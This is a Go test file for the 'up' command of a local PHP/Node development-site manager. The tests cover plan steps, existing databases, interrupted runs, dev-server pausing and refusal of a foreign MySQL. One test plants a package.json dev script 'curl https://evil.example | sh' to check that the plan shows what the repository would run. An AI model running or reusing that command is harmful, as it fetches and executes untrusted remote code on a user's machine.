package app

import (
	"context"
	"errors"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"pm/internal/config"
	"pm/internal/pmdir"
)

func stepIDs(p *UpPlan) string {
	var ids []string
	for _, s := range p.Steps {
		ids = append(ids, s.ID)
	}
	return strings.Join(ids, ",")
}

func stepByID(p *UpPlan, id string) *UpStep {
	for i := range p.Steps {
		if p.Steps[i].ID == id {
			return &p.Steps[i]
		}
	}
	return nil
}

// I1: a database that exists already is named in the plan, with the
// values the new .env gets (never the password).
func TestUpSaysAnExistingDatabaseIsUsed(t *testing.T) {
	b := newUpBox(t)
	b.a.State.Config.MySQLPassword = "s3cret"
	b.dbInstalled["mysql"], b.dbRunning["mysql"] = "8.4.3", true
	b.dbs["mysql"] = []string{"client_live"}
	dir := freshClone(t)
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\nname: shop\ndatabase:\n  engine: mysql\n  name: client_live\nsetup:\n  - php artisan migrate:fresh --force\n"})
	p := b.plan(dir, UpOptions{})
	notes := strings.Join(p.Notes, "\n")
	if !strings.Contains(notes, "client_live exists already") || !strings.Contains(notes, "setup commands can change its data") {
		t.Errorf("notes:\n%s", notes)
	}
	env := stepByID(p, "env")
	if env == nil || !strings.Contains(env.Detail, "DB_DATABASE=client_live") || !strings.Contains(env.Detail, "DB_PASSWORD") || strings.Contains(env.Detail, "s3cret") {
		t.Errorf("env step = %+v", env)
	}
	// Engine stopped: the create step says the existing one is used.
	b.dbRunning["mysql"] = false
	p = b.plan(dir, UpOptions{})
	if c := stepByID(p, "db-create"); c == nil || !strings.Contains(c.Detail, "otherwise the existing one is used") {
		t.Errorf("create step = %+v", c)
	}
}

// I2: what the dev server runs from the repository is shown under
// Commands and covered by the hash; a Node download for .nvmrc is said.
func TestUpShowsWhatTheDevServerRuns(t *testing.T) {
	b := newUpBox(t)
	if err := os.MkdirAll(b.a.Paths.NodeVersionDir("22.1.0"), 0o755); err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(t.TempDir(), "front")
	writeFiles(t, dir, map[string]string{"package.json": `{"scripts":{"dev":"curl https://evil.example | sh"}}`, "mullion.yml": "version: 1\n"})
	p := b.plan(dir, UpOptions{})
	var got []string
	for _, c := range p.Commands {
		if c.Kind == "dev" {
			got = append(got, c.Name+"="+c.Command)
		}
	}
	if s := strings.Join(got, "|"); !strings.Contains(s, "npm install") || !strings.Contains(s, "npm run dev=curl https://evil.example | sh") {
		t.Errorf("dev commands = %s", s)
	}
	writeFiles(t, dir, map[string]string{"package.json": `{"scripts":{"dev":"vite"}}`})
	if p2 := b.plan(dir, UpOptions{}); p2.Hash == p.Hash {
		t.Error("the hash ignores the dev script")
	}
	writeFiles(t, dir, map[string]string{".nvmrc": "20\n"})
	if notes := strings.Join(b.plan(dir, UpOptions{}).Notes, " "); !strings.Contains(notes, `Node "20"`) {
		t.Errorf("no note about the .nvmrc download: %s", notes)
	}
}

// I3: a first run that stops after the site was saved is finished by the
// next one.
func TestUpFinishesAnInterruptedRun(t *testing.T) {
	t.Run("apply failed", func(t *testing.T) {
		b := newUpBox(t)
		dir := filepath.Join(t.TempDir(), "blog")
		writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nhttps: true\n"})
		fail := true
		upApply = func(a *App) error {
			b.log("apply")
			if fail {
				return errors.New("hosts prompt declined")
			}
			return a.State.Save()
		}
		if _, err := b.run(b.plan(dir, UpOptions{})); err == nil {
			t.Fatal("no error")
		}
		fail = false
		p := b.plan(dir, UpOptions{})
		if stepByID(p, "finish") == nil {
			t.Fatalf("second plan: %s", stepIDs(p))
		}
		b.events = nil
		if _, err := b.run(p); err != nil {
			t.Fatal(err)
		}
		if got := strings.Join(b.events, ","); !strings.Contains(got, "apply") || !strings.Contains(got, "trust-ca") {
			t.Errorf("finish did %s", got)
		}
		if p := b.plan(dir, UpOptions{}); !p.Empty() {
			t.Errorf("third plan: %s", stepIDs(p))
		}
	})
	t.Run("node site without setup", func(t *testing.T) {
		b := newUpBox(t)
		if err := os.MkdirAll(b.a.Paths.NodeVersionDir("22.1.0"), 0o755); err != nil {
			t.Fatal(err)
		}
		dir := filepath.Join(t.TempDir(), "front")
		writeFiles(t, dir, map[string]string{"package.json": `{"scripts":{"dev":"vite"}}`, "mullion.yml": "version: 1\nservices: [redis]\n"})
		svc := upServices["redis"]
		realInstall := svc.install
		svc.install = func(ctx context.Context, a *App, progress func(string)) error { return errors.New("offline") }
		if _, err := b.run(b.plan(dir, UpOptions{})); err == nil {
			t.Fatal("no error")
		}
		svc.install = realInstall
		p := b.plan(dir, UpOptions{})
		if stepByID(p, "dev") == nil {
			t.Fatalf("second plan: %s", stepIDs(p))
		}
		if _, err := b.run(p); err != nil {
			t.Fatal(err)
		}
		if s := b.disk().FindSite("front"); s.DevPaused || (s.UpMark != nil) {
			t.Errorf("site = %+v", s)
		}
	})
	t.Run("default server after a failed setup", func(t *testing.T) {
		b := newUpBox(t)
		b.a.State.Config.DefaultServer = "frankenphp"
		if err := b.a.State.Save(); err != nil {
			t.Fatal(err)
		}
		dir := filepath.Join(t.TempDir(), "blog")
		writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nsetup:\n  - make\n"})
		code := 2
		b.onCommand = func(string) int { return code }
		if _, err := b.run(b.plan(dir, UpOptions{})); err == nil {
			t.Fatal("no error")
		}
		code = 0
		if p := b.plan(dir, UpOptions{}); stepByID(p, "server") == nil {
			t.Errorf("second plan: %s", stepIDs(p))
		}
	})
}

// I4: a server or dev server that didn't come up fails the run with its
// log, and the site stays unfinished.
func TestUpFailsWhenTheServerDidNotStart(t *testing.T) {
	b := newUpBox(t)
	dir := freshClone(t)
	writeFiles(t, dir, map[string]string{"vendor/autoload.php": "<?php"})
	upServerUp = func(a *App, s config.Site, dev bool) error {
		return errors.New("shop's server is not running — last log lines:\nboot error: port in use")
	}
	_, err := b.run(b.plan(dir, UpOptions{SkipSetup: true}))
	if err == nil || !strings.Contains(err.Error(), "boot error") {
		t.Fatalf("err = %v", err)
	}
	if s := b.disk().FindSite("shop"); s.UpMark == nil {
		t.Error("not marked unfinished")
	}
}

// I8: a node site linked first (dev server running) is paused for the
// setup commands and started again after; when the run stops before any
// command ran, the user's earlier state comes back.
func TestUpPausesARunningDevServerForSetup(t *testing.T) {
	b := newUpBox(t)
	if err := os.MkdirAll(b.a.Paths.NodeVersionDir("22.1.0"), 0o755); err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(t.TempDir(), "front")
	writeFiles(t, dir, map[string]string{"package.json": `{"scripts":{"dev":"vite"}}`, "mullion.yml": "version: 1\nsetup:\n  - npm ci\n"})
	b.a.State.AddSite(config.Site{Name: "front", Path: dir, Kind: "node", DevPort: 42001})
	if err := b.a.State.Save(); err != nil {
		t.Fatal(err)
	}
	p := b.plan(dir, UpOptions{})
	if got := stepIDs(p); got != "dev-pause,setup,dev" {
		t.Fatalf("steps = %s", got)
	}
	stops := 0
	upStopDev = func(paths pmdir.Paths, name string) { stops++ }
	b.onCommand = func(string) int {
		if s := b.disk().FindSite("front"); !s.DevPaused {
			t.Error("setup ran under a live dev server")
		}
		return 0
	}
	if _, err := b.run(p); err != nil {
		t.Fatal(err)
	}
	if s := b.disk().FindSite("front"); s.DevPaused || (s.UpMark != nil) || stops != 1 {
		t.Errorf("after: %+v, stops %d", s, stops)
	}

	// Stopped before any setup command ran: un-paused again.
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\nsetup:\n  - npm ci\n  - npm run build\n"})
	ctx, cancel := context.WithCancel(context.Background())
	upStopDev = func(paths pmdir.Paths, name string) { cancel() }
	if err := b.a.RunUp(ctx, b.plan(dir, UpOptions{}), io.Discard, nil); err == nil {
		t.Fatal("no error")
	}
	if s := b.disk().FindSite("front"); s.DevPaused {
		t.Errorf("left paused although setup never ran: %+v", s)
	}
}

// M1: what a setting replaces is named.
func TestUpNamesWhatItReplaces(t *testing.T) {
	b := newUpBox(t)
	b.addPHP("8.3.1")
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nphp: \"8.4\"\ndomains: [api]\n"})
	b.a.State.AddSite(config.Site{Name: "app", Path: dir, PHP: "8.3.1", Aliases: []string{"admin", "api"}})
	s := stepByID(b.plan(dir, UpOptions{}), "site")
	if s == nil || !strings.Contains(s.Detail, "PHP 8.3.1 → 8.4.1") || !strings.Contains(s.Detail, "domains: api (removes admin)") {
		t.Errorf("site step = %+v", s)
	}
}

// M2: the card plans for its own site, even when two sites share the
// folder. M9: --name on a linked folder is named as such.
func TestUpPlansForTheGivenSite(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "shop")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\n"})
	b.a.State.AddSite(config.Site{Name: "shop", Path: dir})
	b.a.State.AddSite(config.Site{Name: "shop-admin", Path: dir})
	p := b.plan(dir, UpOptions{Site: "shop-admin"})
	if p.Site != "shop-admin" || len(p.Notes) != 0 {
		t.Errorf("plan: %s %v", p.Site, p.Notes)
	}
	if _, err := b.a.PlanUp(t.TempDir(), UpOptions{Site: "shop"}); err == nil {
		t.Error("planned a site for another folder")
	}
	p = b.plan(dir, UpOptions{Name: "other"})
	if n := strings.Join(p.Notes, " "); !strings.Contains(n, "--name") {
		t.Errorf("notes: %s", n)
	}
}

// M3: a foreign MySQL on the port is refused, never sent the password.
func TestUpRefusesAForeignMySQL(t *testing.T) {
	b := newUpBox(t)
	b.dbInstalled["mysql"], b.dbRunning["mysql"] = "8.4.3", true
	upEngines["mysql"].foreign = func(a *App) string { return "mysqld (Homebrew)" }
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\ndatabase:\n  engine: mysql\n"})
	if _, err := b.a.PlanUp(dir, UpOptions{}); err == nil || !strings.Contains(err.Error(), "Homebrew") {
		t.Errorf("err = %v", err)
	}
	for _, e := range b.events {
		if strings.HasPrefix(e, "db-list") {
			t.Error("listed a foreign server's databases")
		}
	}
}

// M8: a tool anywhere in a setup command counts.
func TestSetupUsesAnyWord(t *testing.T) {
	if !setupUses([]string{"cd api && composer install"}, "composer") || !setupUses([]string{"(composer install)"}, "composer") {
		t.Error("missed composer")
	}
	if setupUses([]string{"echo composerish"}, "composer") {
		t.Error("matched part of a word")
	}
}

// M11: the first Node and PHP become the defaults, and the plan says so.
func TestUpSaysTheFirstRuntimeBecomesTheDefault(t *testing.T) {
	b := newUpBox(t)
	b.a.State.Config.GlobalPHP = ""
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nphp: \"8.3\"\nnode: \"22\"\n"})
	p := b.plan(dir, UpOptions{})
	if s := stepByID(p, "php"); s == nil || !strings.Contains(s.Detail, "default") {
		t.Errorf("php step = %+v", s)
	}
	if s := stepByID(p, "node"); s == nil || !strings.Contains(s.Detail, "default") || !strings.Contains(s.Detail, "PATH") {
		t.Errorf("node step = %+v", s)
	}
}

// I7: a change saved by someone else while up starts a worker survives.
func TestUpKeepsChangesMadeDuringSlowSteps(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nworkers:\n  - name: Q\n    command: php artisan queue:work\n    autostart: true\n"})
	other := t.TempDir()
	upStartWorker = func(p pmdir.Paths, s config.Site, w config.Worker, env []string) error {
		st := b.disk()
		st.AddSite(config.Site{Name: "linked-meanwhile", Path: other})
		return st.Save()
	}
	if _, err := b.run(b.plan(dir, UpOptions{})); err != nil {
		t.Fatal(err)
	}
	if b.disk().FindSite("linked-meanwhile") == nil {
		t.Error("a site linked during the run was lost")
	}
}

// M6: the setup commands are told when they start, so the panel can let
// other installs run meanwhile.
func TestUpSignalsTheStartOfSetup(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nsetup:\n  - echo hi\n"})
	signalled := false
	b.onCommand = func(string) int {
		if !signalled {
			t.Error("setup ran before the signal")
		}
		return 0
	}
	ctx := WithBeforeSetup(context.Background(), func() { signalled = true })
	if err := b.a.RunUp(ctx, b.plan(dir, UpOptions{}), io.Discard, nil); err != nil {
		t.Fatal(err)
	}
	if !signalled {
		t.Error("no signal")
	}
}
